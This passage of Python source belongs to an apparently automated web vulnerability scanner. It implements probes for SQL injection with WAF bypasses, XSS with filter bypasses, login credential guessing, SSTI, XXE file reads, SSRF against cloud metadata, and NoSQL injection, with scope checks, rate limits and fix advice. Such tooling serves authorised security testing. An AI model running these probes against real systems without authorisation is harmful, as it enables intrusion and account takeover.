    def _archive_output(self, action: Action, result: ToolResult) -> ToolResult:
        if action.tool != 'tool_output_read':
            from ccode.output_logs import OutputLogs, preview
            log_id = result.metadata.get('log_id')
            if len(result.output) > 6000 or log_id:
                if not log_id:
                    log_id = OutputLogs(self.terminal.audit_path.parent, self.terminal.session_id).save(result.output)
                result.metadata['log_id'] = log_id
                logs = OutputLogs(self.terminal.audit_path.parent, self.terminal.session_id)
                limited = (logs.root / (log_id + '.meta.json')).exists()
                result.metadata['archive_limited'] = bool(result.metadata.get('archive_limited') or limited)
                if result.metadata.get('archive_limited'):
                    result.output += '\n[归档达到容量上限，完整输出不可恢复。]'
                result.output = preview(result.output, 5600) + f'\n[Archived output: tool_output_read(log_id="{log_id}", offset=0); offsets count characters.]'
        elif result.ok:
            result.output += f"\n[next_offset={result.metadata.get('next_offset')}]"
        return result

    # ---- HTTP Request ----

    async def _http_request(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        kwargs: dict[str, Any] = {"headers": action.headers or {}, "params": action.params or {}}
        method_map = {
            "POST": lambda: self.client.post(url, json=action.json_data, data=action.data or {}, **kwargs),
            "PUT":  lambda: self.client.put(url, data=action.data or {}, **kwargs),
            "DELETE": lambda: self.client.delete(url, **kwargs),
            "PATCH": lambda: self.client.patch(url, data=action.data or {}, **kwargs),
            "OPTIONS": lambda: self.client.options(url, **kwargs),
            "HEAD": lambda: self.client.head(url, **kwargs),
        }
        fn = method_map.get(action.method)
        response = await fn() if fn else await self.client.get(url, **kwargs)
        body = response.text[:6000]
        flags = self._check_for_flags(body, response_headers(response), str(response.url))
        secrets = self._check_secrets(body, str(response.url))
        output = self._format_http_response(response, body)
        if secrets:
            output += "\n\n[!] SECRETS FOUND:\n" + "\n".join(f"  [{t}] {s}" for t, s in secrets)
        meta: dict[str, Any] = {"status_code": response.status_code, "url": str(response.url), "flags_found": flags}
        if flags:
            meta["flag"] = flags[0]
        if secrets:
            meta["secrets"] = secrets
        return ToolResult(ok=True, output=output, metadata=meta)

    async def _bounded_gather(self, coros: list[Any], concurrency: int = 12) -> list[Any]:
        """Run awaitables with bounded concurrency while preserving input order."""
        if not coros:
            return []
        sem = asyncio.Semaphore(max(1, concurrency))

        async def _run_one(coro: Any) -> Any:
            async with sem:
                return await coro

        return list(await asyncio.gather(*(_run_one(c) for c in coros)))

    async def _cached_get(self, url: str, timeout: float = 15.0) -> httpx.Response:
        """Short-lived safe GET cache to avoid redundant GET / fetches across recon steps."""
        cookie_count = len(list(self.cookie_jar.jar)) if self.cookie_jar.jar else 0
        key = (url, cookie_count)
        now = time.monotonic()
        cached = self._get_cache.get(key)
        if cached and (now - cached[0]) < 12.0:
            return cached[1]
        resp = await self.client.get(url, timeout=timeout)
        if resp.status_code == 200 and len(resp.content) <= 256 * 1024:
            if len(self._get_cache) >= 32:
                self._get_cache.pop(next(iter(self._get_cache)))
            self._get_cache[key] = (now, resp)
        return resp

    # ---- Directory Bruteforce ----

    async def _directory_bruteforce(self, action: Action) -> ToolResult:
        await self._rate_limit()
        base_path = action.path or ""
        wordlist = action.wordlist or self._common_paths
        found = []
        output = f"Directory bruteforce on {self.target}{base_path}\n\n"
        # Soft-404 fingerprint: apps that answer 200 for unknown paths would
        # otherwise make every wordlist entry look like a hit.
        probe_status, probe_len = 0, -1
        head_supported = True
        try:
            probe_url = urljoin(self.target, base_path.rstrip("/") +
                                f"/cf-notfound-{random.randint(100000, 999999)}")
            self.scope.assert_url_allowed(probe_url)
            head_probe = await self.client.head(probe_url, timeout=5)
            if head_probe.status_code in (405, 501):
                head_supported = False
            probe = await self.client.get(probe_url, timeout=5)
            probe_status, probe_len = probe.status_code, len(probe.text)
        except Exception:
            pass

        async def _probe_path(path: str) -> tuple[str, int, list[str]] | None:
            full = base_path.rstrip("/") + path
            url = urljoin(self.target, full)
            self.scope.assert_url_allowed(url)
            try:
                if head_supported:
                    resp = await self.client.head(url, timeout=5)
                    status = resp.status_code
                    if status in (405, 501):
                        resp = await self.client.get(url, timeout=5)
                        status = resp.status_code
                else:
                    resp = await self.client.get(url, timeout=5)
                    status = resp.status_code
                if status in (404, 403, 400, 405, 501):
                    return None
                flags: list[str] = []
                if status == 200:
                    get_r = resp if resp.request.method == "GET" else await self.client.get(url, timeout=5)
                    body = get_r.text
                    if probe_len >= 0 and probe_status == 200:
                        tolerance = max(24, int(probe_len * 0.05))
                        if abs(len(body) - probe_len) <= tolerance:
                            return None
                    flags = self._check_for_flags(body, response_headers(get_r), url)
                return full, status, flags
            except Exception:
                return None

        results = await self._bounded_gather([_probe_path(p) for p in wordlist], concurrency=16)
        for item in results:
            if item is None:
                continue
            full, status, flags = item
            if flags:
                output += f"\n  [!] FLAG: {', '.join(flags)}\n"
            found.append((full, status))
            output += f"[+] {full:45s} {status}\n"
        if not found:
            output += "[-] No directories found."
        meta: dict[str, Any] = {"found_paths": found}
        if any("flag" in p.lower() for p, _ in found):
            meta["possible_flag_location"] = True
        return ToolResult(ok=True, output=output, metadata=meta)

    # ---- SQLi Test (with Diffing) ----

    async def _sql_injection_test(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        output = f"SQL Injection test on {url}\n\n"
        indicators = ["SQL syntax", "mysql_fetch", "ORA-", "PostgreSQL", "SQLite",
                      "Warning: mysql", "Unclosed quotation", "Microsoft OLE DB",
                      "ODBC Driver", "SQLSTATE", "syntax error"]
        keys: list[str] = []
        base_url = url.split("?", 1)[0]
        if action.param_name:
            keys.append(action.param_name)
        if "?" in url:
            qs = url.split("?", 1)[1]
            for pair in qs.split("&"):
                if "=" in pair:
                    k = pair.split("=", 1)[0]
                    if k and k not in keys:
                        keys.append(k)
        if not keys and self._discovered_params:
            for dp in self._discovered_params:
                if dp.method == "GET" and dp.name not in keys:
                    keys.append(dp.name)
                    if len(keys) >= 6:
                        break
        if not keys:
            keys = ["id", "q", "search", "user"]

        payloads = [action.test_payload] if action.test_payload else list(self._sqli_payloads)
        fast_payloads = [p for p in payloads if "SLEEP" not in p.upper()]
        slow_payloads = [p for p in payloads if "SLEEP" in p.upper()]

        for key in keys:
            await self.diff.take_baseline(f"sqli_{key}", self.client, base_url, params={key: "1"})

            async def _probe_sqli(payload: str, k: str = key):
                try:
                    start = time.monotonic()
                    r = await self.client.get(f"{base_url}?{k}={urllib.parse.quote(payload)}", timeout=10)
                    elapsed = (time.monotonic() - start) * 1000
                    return payload, r, elapsed
                except Exception:
                    return payload, None, 0.0

            found = False
            for batch in (fast_payloads, slow_payloads):
                if not batch or found:
                    continue
                probed = await self._bounded_gather([_probe_sqli(p) for p in batch], concurrency=8)
                for payload, r, elapsed in probed:
                    if r is None:
                        continue
                    body = r.text[:5000]
                    matched_ind = next((ind for ind in indicators if ind in body), None)
                    anomalies = self.diff.compare(f"sqli_{key}", r.status_code, len(r.text), elapsed, body)
                    if matched_ind:
                        output += f"[!] SQLi detected: {key}={payload} -> {matched_ind}\n"
                        self._add_vuln("SQL Injection", "critical", url,
                            f"Parameter '{key}' with payload '{payload}' triggered error: {matched_ind}",
                            "Use parameterized queries / prepared statements.")
                        found = True
                        break
                    if anomalies:
                        output += f"[?] Anomaly with {key}={payload[:30]}: {', '.join(anomalies)}\n"
                    if r.status_code == 403:
                        bypasses = WAF_BYPASS_ENCODINGS.get("sql", [])
                        bypass_res = await self._bounded_gather(
                            [_probe_sqli(bp, key) for _, bp in bypasses], concurrency=8
                        )
                        for (bname, bp), (_, r2, _) in zip(bypasses, bypass_res):
                            if r2 is None:
                                continue
                            hit_ind = next((ind for ind in indicators if ind in r2.text[:3000]), None)
                            if hit_ind:
                                output += f"[!] SQLi with WAF bypass ({bname}): {hit_ind}\n"
                                self._add_vuln("SQL Injection (WAF bypassed)", "critical", url,
                                    f"WAF bypass '{bname}' with '{bp}'", "Use parameterized queries.")
                                found = True
                                break
                    if found:
                        break
        return ToolResult(ok=True, output=output, metadata={"tested": True})

    # ---- XSS Test (context-aware reflected + stored + DOM) ----

    async def _xss_test(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        output = f"XSS test: {url}\n\n"

        run_id = random.randint(100000, 999999)
        tested = 0
        confirmed: list[str] = []
        suspects: list[str] = []

        async def send(endpoint: str, name: str, value: str, method: str):
            """Send one request with `name=value` merged into any existing query."""
            if "?" in endpoint:
                base, qs = endpoint.split("?", 1)
                query = dict(urllib.parse.parse_qsl(qs, keep_blank_values=True))
            else:
                base, query = endpoint, {}
            query[name] = value
            if method == "POST":
                return await self.client.post(base, data={name: value}, timeout=10)
            return await self.client.get(base, params=query, timeout=10)

        # ---- 1. Build the candidate parameter list -------------------------
        candidates: list[tuple[str, str, str]] = []   # (name, method, endpoint)
        seen: set[tuple[str, str, str]] = set()

        def add_candidate(name: str, method: str, endpoint: str) -> None:
            key = (name, method, endpoint)
            if key not in seen and len(candidates) < 12:
                seen.add(key)
                candidates.append(key)

        if action.param_name:
            method = action.method if action.method in ("GET", "POST") else "GET"
            add_candidate(action.param_name, method, url)

        if "?" in url:
            base = url.split("?", 1)[0]
            for pair in url.split("?", 1)[1].split("&"):
                if "=" in pair:
                    add_candidate(pair.split("=", 1)[0], "GET", base)

        if not action.param_name:
            # Pull live forms so POST bodies get tested too, not just query strings.
            try:
                page = await self.client.get(url, timeout=10)
                forms = parse_html_params(page.text[:30000], url)
                if forms:
                    self._discovered_params = forms
            except Exception:
                page = None
            for p in getattr(self, "_discovered_params", [])[:6]:
                method = p.method if p.method in ("GET", "POST") else "GET"
                endpoint = urljoin(url, p.endpoint) if p.endpoint else url
                add_candidate(p.name, method, endpoint)
            for common in ("q", "search", "name", "id", "msg", "comment",
                           "user", "keyword", "title", "input"):
                add_candidate(common, "GET", url.split("?", 1)[0])

        if not candidates:
            add_candidate("q", "GET", url)

        # ---- 2. Reflected XSS: taint, classify context, break out ----------
        for name, method, endpoint in candidates:
            # POST bodies usually land in persistent storage — check that first so
            # a stored payload is not also reported as a separate reflected finding.
            if method == "POST":
                stored_label = await self._xss_stored_probe(url, endpoint, name, method, run_id)
                if stored_label:
                    output += (f"[!] Stored XSS — payload submitted via POST '{name}' and replayed "
                               f"unescaped ({stored_label})\n")
                    self._add_vuln(
                        f"Stored XSS — {name}", "high", endpoint,
                        f"Payload submitted through '{name}' (POST {endpoint}) was replayed "
                        f"unescaped when the page was re-fetched ({stored_label}).",
                        "Encode output on render, validate on input, and set a strict CSP.",
                    )
                    confirmed.append(f"{name}/stored")
                    continue
            marker = f"cfx{run_id}{random.randint(100, 999)}"
            try:
                probe = await send(endpoint, name, marker, method)
            except Exception as exc:
                output += f"  [-] {method} {name}: request failed ({exc})\n"
                continue
            tested += 1
            body = probe.text[:20000]
            if marker not in body:
                continue                      # param is not reflected at all
            contexts = _find_reflection_contexts(body, marker)
            if not contexts:
                continue
            ctx_names = sorted({c["context"] for c in contexts})
            output += f"[+] {method} {endpoint} -> '{name}' reflects input (contexts: {', '.join(ctx_names)})\n"

            for ctx_info in contexts:
                ctx = ctx_info["context"]
                payloads = XSS_CONTEXT_PAYLOADS.get(ctx, XSS_CONTEXT_PAYLOADS["html_text"])
                for breakout, label in payloads:
                    payload = f"{marker}{breakout}"
                    try:
                        r = await send(endpoint, name, payload, method)
                    except Exception:
                        continue
                    tested += 1
                    rbody = r.text[:20000]
                    if marker not in rbody:
                        continue
                    if breakout in rbody:
                        # Raw breakout survived -> the sink is reachable.
                        severity = "high" if ctx in {"html_text", "js_code", "js_string"} else "medium"
                        output += (f"  [!] Reflected XSS — {method} '{name}' in {ctx} "
                                   f"via {label}: payload echoed unescaped\n")
                        evidence = (f"Parameter '{name}' ({method} {endpoint}) reflects into a "
                                    f"{ctx} context; breakout '{breakout}' ({label}) was returned "
                                    f"unescaped in the response body.")
                        title = f"Reflected XSS — {name} ({ctx})"
                        self._add_vuln(
                            title, severity, endpoint, evidence,
                            "Apply context-aware output encoding (HTML entity encode in text/attribute "
                            "contexts, JS escape inside <script>), add a strict Content-Security-Policy, "
                            "and prefer safe DOM APIs over innerHTML/document.write.",
                        )
                        confirmed.append(f"{name}/{ctx}/{label}")
                        break
                    if html_escape(breakout) in rbody or html_escape(breakout, quote=False) in rbody:
                        output += (f"  [i] '{name}' in {ctx}: '{label}' was HTML-encoded "
                                   f"(filter present) — trying bypass variants\n")
                        hit = await self._xss_filter_bypass(
                            send, endpoint, name, method, marker, output)
                        tested += hit[1]
                        if hit[0]:
                            confirmed.append(f"{name}/{ctx}/bypass:{hit[0]}")
                            self._add_vuln(
                                f"Reflected XSS (filter bypass) — {name}",
                                "high", endpoint,
                                f"Output encoding on '{name}' was bypassed with '{hit[0]}'; the payload "
                                f"reached the DOM as live markup.",
                                "Do not rely on blacklist filtering. Use context-aware output encoding "
                                "plus a strict CSP.",
                            )
                        break
            # ---- 3. Stored XSS: submit and re-read the page ----------------
            stored_label = await self._xss_stored_probe(url, endpoint, name, method, run_id)
            if stored_label:
                output += f"  [!] Stored XSS — payload persisted via {method} '{name}' ({stored_label})\n"
                self._add_vuln(
                    f"Stored XSS — {name}", "high", endpoint,
                    f"Payload submitted through '{name}' ({method} {endpoint}) was replayed unescaped "
                    f"when the page was re-fetched ({stored_label}).",
                    "Encode output on render, validate on input, and set a strict CSP.",
                )
                confirmed.append(f"{name}/stored")

        # ---- 4. DOM XSS heuristics ----------------------------------------
        dom_hits = await self._xss_dom_scan(url)
        if dom_hits:
            output += "\n[?] DOM XSS candidates (source -> sink in client-side JS):\n"
            for hit in dom_hits[:6]:
                output += f"    {hit}\n"
                suspects.append(hit)
            self._add_vuln(
                "Potential DOM XSS", "medium", url,
                "Client-side JS routes a user-controllable source into an HTML/JS sink: "
                + "; ".join(dom_hits[:3]),
                "Avoid feeding location.hash/search, document.referrer or postMessage data into "
                "innerHTML/eval. Use textContent and validated, allowlisted values.",
            )

        # ---- 5. Summary ----------------------------------------------------
        if not confirmed:
            output += f"[-] No confirmed reflected/stored XSS across {tested} probes.\n"
        output += f"[i] {len(confirmed)} confirmed, {tested} requests issued.\n"
        return ToolResult(
            ok=True, output=output,
            metadata={"xss_tested": True, "probes": tested, "confirmed": confirmed,
                      "dom_suspects": suspects},
        )

    async def _xss_filter_bypass(self, send, endpoint: str, name: str, method: str,
                                 marker: str, output: str) -> tuple[str | None, int]:
        """Try encoded / obfuscated variants when the plain payload is escaped."""
        tested = 0
        for payload_src, label in XSS_BYPASS_PAYLOADS:
            try:
                r = await send(endpoint, name, f"{marker}{payload_src}", method)
            except Exception:
                continue
            tested += 1
            rbody = r.text[:20000]
            if marker not in rbody:
                continue
            if payload_src in rbody:
                output += f"      [!] Filter bypassed with {label}: '{payload_src[:48]}' rendered raw\n"
                return payload_src, tested
        return None, tested

    async def _xss_stored_probe(self, page_url: str, endpoint: str, name: str,
                                method: str, run_id: int) -> str | None:
        """Submit a marked payload, re-fetch the page, and see if it comes back raw."""
        marker = f"cfst{run_id}{random.randint(100, 999)}"
        payload = f"{marker}<script>alert(1)</script>"
        try:
            if method == "POST":
                await self.client.post(endpoint, data={name: payload}, timeout=10)
            else:
                await self.client.get(endpoint, params={name: payload}, timeout=10)
            for check_url in dict.fromkeys([page_url, endpoint]):
                replay = await self.client.get(check_url, timeout=10)
                rbody = replay.text[:20000]
                if marker in rbody and f"<script>alert(1)</script>" in rbody:
                    return f"persisted at {check_url}"
        except Exception:
            return None
        return None

    async def _xss_dom_scan(self, url: str) -> list[str]:
        """Look for user-controlled sources flowing into DOM sinks in JS."""
        hits: list[str] = []
        scripts: list[tuple[str, str]] = []
        try:
            page = await self._cached_get(url, timeout=10)
        except Exception:
            return hits
        page_text = page.text[:60000]
        for m in INLINE_SCRIPT_RE.finditer(page_text):
            scripts.append(("<inline>", m.group(1)))
        js_urls = SCRIPT_SRC_ANY_RE.findall(page_text)[:8]

        async def _fetch_js(src: str) -> tuple[str, str] | None:
            try:
                js_resp = await self._cached_get(urljoin(url, src), timeout=8)
                return src, js_resp.text[:60000]
            except Exception:
                return None

        fetched = await self._bounded_gather([_fetch_js(s) for s in js_urls], concurrency=8)
        for item in fetched:
            if item is not None:
                scripts.append(item)
        for label, code in scripts:
            sources = [s for s in DOM_XSS_SOURCES if s in code]
            sinks = [s for s in DOM_XSS_SINKS if s in code]
            if sources and sinks:
                hits.append(f"{label}: {sources[0]} -> {sinks[0]}")
        return hits[:10]

    # ---- Weak Password Audit ----

    async def _weak_password_test(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        output = f"Weak password audit on {url}\n\n"
        try:
            page = await self.client.get(url, timeout=10)
        except Exception as e:
            return ToolResult(ok=False, output=f"Could not fetch login page: {_err_text(e)}", metadata={})

        attempts = self._credential_candidates(limit=24)
        if self._is_basic_auth_challenge(page):
            output += "[+] HTTP Basic Auth challenge detected.\n"
            output += f"[i] Attempt cap: {len(attempts)} low-rate built-in checks\n\n"
            basic_result = await self._test_basic_auth(url, attempts)
            output += basic_result.output
            return basic_result if not basic_result.ok else ToolResult(
                ok=True,
                output=output,
                metadata={
                    "tested": True,
                    "auth_type": "basic",
                    "found": bool(basic_result.metadata.get("found")),
                    "attempts": len(attempts),
                },
            )

        form = self._detect_login_form(page.text, str(page.url))
        if not form:
            form = await self._discover_login_form(url)

        if not form:
            api_result = await self._test_common_auth_endpoints(attempts)
            output += api_result.output
            if api_result.metadata.get("tested"):
                return ToolResult(
                    ok=True,
                    output=output,
                    metadata={
                        "tested": True,
                        "auth_type": "api",
                        "found": bool(api_result.metadata.get("found")),
                        "attempts": api_result.metadata.get("attempts", 0),
                    },
                )
            output += "[-] No HTTP Basic Auth challenge, password form, or common auth API detected. Provide a login path or import a Burp/raw request.\n"
            return ToolResult(ok=True, output=output, metadata={"tested": False, "reason": "no_login_form"})
        if form.get("method") == "BASIC":
            basic_url = form["url"]
            self.scope.assert_url_allowed(basic_url)
            output += f"[+] HTTP Basic Auth challenge detected at {basic_url}.\n"
            output += f"[i] Attempt cap: {len(attempts)} low-rate built-in checks\n\n"
            basic_result = await self._test_basic_auth(basic_url, attempts)
            output += basic_result.output
            return ToolResult(
                ok=True,
                output=output,
                metadata={
                    "tested": True,
                    "auth_type": "basic",
                    "found": bool(basic_result.metadata.get("found")),
                    "attempts": len(attempts),
                },
            )

        login_url = form["url"]
        self.scope.assert_url_allowed(login_url)
        username_field = form["username_field"]
        password_field = form["password_field"]
        method = form["method"]
        base_fields = dict(form["fields"])

        output += f"[+] Form: {method} {login_url}\n"
        output += f"[+] Fields: username={username_field}, password={password_field}\n"
        output += f"[i] Attempt cap: {len(attempts)} low-rate built-in checks\n\n"

        baseline = await self._submit_login_probe(login_url, method, {
            **base_fields,
            username_field: "cyberfox_invalid_user",
            password_field: "cyberfox_invalid_password",
        })
        found: tuple[str, str] | None = None
        for username, password in attempts:
            await self._rate_limit()
            probe = await self._submit_login_probe(login_url, method, {
                **base_fields,
                username_field: username,
                password_field: password,
            })
            if self._looks_like_login_success(baseline, probe):
                found = (username, password)
                output += f"[!] Weak credential likely valid: {username}:{password}\n"
                self._add_vuln(
                    "Weak Login Credentials",
                    "critical",
                    login_url,
                    f"Built-in weak credential audit indicated valid login for '{username}:{password}'.",
                    "Disable default accounts, enforce strong passwords, lockouts, and MFA.",
                )
                break

        if not found:
            output += "[-] No weak credentials detected with the built-in capped dictionary.\n"
        return ToolResult(ok=True, output=output, metadata={"tested": True, "found": bool(found), "attempts": len(attempts)})

    async def _burp_weak_password_replay(self, action: Action) -> ToolResult:
        await self._rate_limit()
        if not action.file_id:
            return ToolResult(ok=False, output="Error: file_id required. Upload a Burp/raw HTTP request first.", metadata={})
        upload_dir = Path(os.environ.get("CYBERFOX_DATA_DIR", ".")) / "cyberfox_uploads"
        matches = list(upload_dir.glob(f"{action.file_id}_*"))
        if not matches:
            return ToolResult(ok=False, output=f"Error: file {action.file_id} not found", metadata={})

        raw = matches[0].read_text(encoding="utf-8", errors="replace")
        request = self._parse_raw_http_request(raw)
        if not request:
            return ToolResult(ok=False, output="Could not parse uploaded raw HTTP request.", metadata={})

        parsed_target = urlparse(self.target)
        host = request["headers"].get("host") or parsed_target.netloc
        scheme = parsed_target.scheme or "http"
        replay_url = urljoin(f"{scheme}://{host}", request["path"])
        self.scope.assert_url_allowed(replay_url)

        body_fields = dict(urllib.parse.parse_qsl(request["body"], keep_blank_values=True))
        username_field, password_field = self._guess_login_fields(body_fields)
        if not username_field or not password_field:
            return ToolResult(ok=True, output="[-] Could not identify username/password fields in raw request body.", metadata={"tested": False})

        headers = {
            key: value for key, value in request["headers"].items()
            if key.lower() not in {"host", "content-length", "cookie"}
        }
        cookie = request["headers"].get("cookie")
        if cookie:
            headers["Cookie"] = cookie

        attempts = self._credential_candidates(limit=24)
        output = f"Burp/raw weak password replay on {replay_url}\n\n"
        output += f"[+] Fields: username={username_field}, password={password_field}\n"
        output += f"[i] Attempt cap: {len(attempts)} low-rate built-in checks\n\n"

        baseline = await self._submit_login_probe(
            replay_url,
            request["method"],
            {**body_fields, username_field: "cyberfox_invalid_user", password_field: "cyberfox_invalid_password"},
            headers=headers,
        )
        found: tuple[str, str] | None = None
        for username, password in attempts:
            await self._rate_limit()
            probe = await self._submit_login_probe(
                replay_url,
                request["method"],
                {**body_fields, username_field: username, password_field: password},
                headers=headers,
            )
            if self._looks_like_login_success(baseline, probe):
                found = (username, password)
                output += f"[!] Weak credential likely valid: {username}:{password}\n"
                self._add_vuln(
                    "Weak Login Credentials (Burp Replay)",
                    "critical",
                    replay_url,
                    f"Raw request replay indicated valid login for '{username}:{password}'.",
                    "Disable default accounts, enforce strong passwords, lockouts, and MFA.",
                )
                break

        if not found:
            output += "[-] No weak credentials detected with the built-in capped dictionary.\n"
        return ToolResult(ok=True, output=output, metadata={"tested": True, "found": bool(found), "attempts": len(attempts)})

    # ---- SSTI Test (with Diffing) ----

    async def _ssti_test(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        param = action.param_name or "input"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        output = f"SSTI test on {url} (param: {param})\n\n"
        await self.diff.take_baseline(f"ssti_{param}", self.client, url, params={param: "test"})
        for payload, engine in SSTI_PAYLOADS:
            try:
                import time as _time
                start = _time.monotonic()
                r = await self.client.get(url, params={param: payload}, timeout=10)
                elapsed = (_time.monotonic() - start) * 1000
                body = r.text[:4000]
                if "49" in body and "7*7" in payload:
                    output += f"[!] SSTI found: {engine} - math evaluated to 49\n"
                    self._add_vuln(f"SSTI - {engine}", "critical", url,
                        f"Payload '{payload}' evaluated to 49", "Never trust user input in templates.")
                    break
                anomalies = self.diff.compare(f"ssti_{param}", r.status_code, len(r.text), elapsed, body)
                if "status:" in str(anomalies) or "length:" in str(anomalies):
                    output += f"[?] SSTI anomaly with {engine}: {', '.join(anomalies)}\n"
            except Exception:
                continue
        if "[!]" not in output and "[?]" not in output:
            output += "[-] No SSTI detected."
        return ToolResult(ok=True, output=output, metadata={"ssti_tested": True})

    # ---- XXE Test (New) ----

    async def _xxe_test(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        output = f"XXE test on {url}\n\n"
        for payload in XXE_PAYLOADS:
            try:
                r = await self.client.post(url, content=payload, headers={"Content-Type": "application/xml"}, timeout=10)
                body = r.text[:4000]
                if "root:" in body or "daemon:" in body or "for 16-bit app support" in body.lower():
                    output += f"[!] XXE found: /etc/passwd or win.ini disclosed!\n"
                    self._add_vuln("XXE Injection", "high", url, "XML parser resolved external entity to local file.", "Disable external entity processing in XML parser.")
                    break
            except Exception:
                continue
        if "[!]" not in output:
            output += "[-] No XXE detected."
        return ToolResult(ok=True, output=output, metadata={"xxe_tested": True})

    # ---- SSRF Test (New) ----

    async def _ssrf_test(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        param = action.param_name or "url"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        output = f"SSRF test on {url} (param: {param})\n\n"
        for payload in SSRF_PAYLOADS:
            try:
                r = await self.client.get(url, params={param: payload}, timeout=8)
                body = r.text[:4000]
                if ("ami-id" in body or "instance-id" in body) and "169.254" in payload:
                    output += f"[!] SSRF: AWS metadata accessible via {payload}\n"
                    self._add_vuln("SSRF - AWS Metadata", "critical", url, f"Parameter '{param}' accessed AWS metadata.", "Restrict URL fetching to allowlist.")
                elif "redis_version" in body.lower():
                    output += f"[!] SSRF: Redis accessible via {payload}\n"
                    self._add_vuln("SSRF - Internal Service", "high", url, f"Parameter '{param}' reached internal Redis.", "Restrict outbound requests.")
            except Exception:
                continue
        if "[!]" not in output:
            output += "[-] No SSRF detected."
        return ToolResult(ok=True, output=output, metadata={"ssrf_tested": True})

    # ---- NoSQL Injection Test (New) ----

    async def _nosql_injection_test(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        output = f"NoSQL Injection test on {url}\n\n"
        for payload in NOSQL_PAYLOADS:
            try:
                r = await self.client.post(url, json=payload, headers={"Content-Type": "application/json"}, timeout=10)
                body = r.text[:4000]
                if r.status_code == 200 and ("error" not in body.lower()):
                    output += f"[!] NoSQLi possible with: {json.dumps(payload)}\n"
                    self._add_vuln("NoSQL Injection", "high", url, f"Injection payload bypassed auth: {json.dumps(payload)}", "Sanitize input, use parameterized queries.")
            except Exception:
                continue
        if "[!]" not in output:
            output += "[-] No NoSQL injection detected."
        return ToolResult(ok=True, output=output, metadata={"nosqli_tested": True})

    # ---- Secrets Scan (New) ----

    async def _secrets_scan(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        r = await self.client.get(url, timeout=15)
        body = r.text
        output = f"Secrets scan on {url} ({len(body)} bytes)\n\n"
        found_any = False
        for pattern, label in SECRET_PATTERNS:
            matches = pattern.findall(body)
            for m in set(matches):
                masked = m[:12] + "***" if len(m) > 15 else "***"
                output += f"[!] {label}: {masked}\n"
                found_any = True
                self._add_vuln(f"Secret Leak - {label}", "critical", url, f"Found: {masked}", "Remove secrets from client-side code.")
        if not found_any:
            output += "[-] No secrets found."
        return ToolResult(ok=True, output=output, metadata={"secrets_found": found_any})

    # ---- Fingerprint (New) ----

    async def _fingerprint(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        r = await self._cached_get(url, timeout=15)
        headers = response_headers(r)
        body = r.text[:8000]
        output = f"Technology fingerprint for {url}\n\n"
        detected = []
        # Header-based
        for header, techs in TECH_FINGERPRINTS_COMPILED.items():
            val = headers.get(header, "")
            if not val:
                continue
            for tech, patterns in techs.items():
                if any(pat.search(val) for pat in patterns):
                    detected.append(tech)
                    output += f"[+] {tech:20s} via {header}: {val[:60]}\n"
        # HTML-based
        for name, rules in HTML_FINGERPRINTS.items():
            for pat, label in rules:
                if pat.search(body):
                    detected.append(label)
                    output += f"[+] {label:20s} via HTML content\n"
                    break
        # Cookies
        set_cookie = headers.get("Set-Cookie", "")
        if set_cookie:
            cookie_techs = TECH_FINGERPRINTS_COMPILED.get("Set-Cookie", {})
            for cookie in set_cookie.split(","):
                for tech, patterns in cookie_techs.items():
                    if any(pat.search(cookie) for pat in patterns):
                        detected.append(tech)
                        output += f"[+] {tech:20s} via Cookie: {cookie[:60]}\n"
        # Server banner
        server = headers.get("Server", "")
        if server:
            output += f"\n  Server: {server}\n"
        if not detected:
            output += "[-] No identifiable technologies."
        return ToolResult(ok=True, output=output, metadata={"technologies": list(set(detected)), "server": server})

    # ---- WAF Detect (New) ----

    async def _waf_detect(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        waf_test_url = f"{url}{'?' if '?' not in url else '&'}id=1%20AND%201=1"
        r = await self.client.get(waf_test_url, timeout=10)
        headers = response_headers(r)
        body = r.text[:4000]
        output = f"WAF detection on {url}\n\n"
        found = []
        header_vals = list(headers.values())
        cookies = headers.get("Set-Cookie", "").split(",")
        for name, sigs in WAF_SIGNATURES_COMPILED.items():
            for pat, loc in sigs:
                if loc == "header":
                    if any(pat.search(v) for v in header_vals):
                        found.append(name)
                        output += f"[+] {name} detected via header\n"
                        break
                elif loc == "cookie":
                    if any(pat.search(v) for v in cookies):
                        found.append(name)
                        output += f"[+] {name} detected via cookie\n"
                        break
                elif loc == "body" and pat.search(body):
                    found.append(name)
                    output += f"[+] {name} detected via response body\n"
        if r.status_code == 403:
            output += "[!] Request blocked (403), likely WAF in place.\n"
            self._add_vuln("WAF Detected", "info", url, f"Possible WAF: {', '.join(found) if found else 'Unknown'}", "Adjust scan techniques for WAF bypass if needed.")
        if not found and r.status_code != 403:
            output += "[-] No WAF detected."
        return ToolResult(ok=True, output=output, metadata={"waf": list(set(found)), "status": r.status_code})

    # ---- JS Crawler (New) ----

    async def _crawl_js(self, action: Action) -> ToolResult:
        await self._rate_limit()
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        output = f"JS crawl on {url}\n\n"
        r = await self._cached_get(url, timeout=15)
        body = r.text[:20000]
        script_urls = SCRIPT_SRC_JS_RE.findall(body)[:8]
        found_endpoints = set()
        found_secrets = set()
        found_hosts = set()

        async def _fetch_script(script_src: str) -> str | None:
            try:
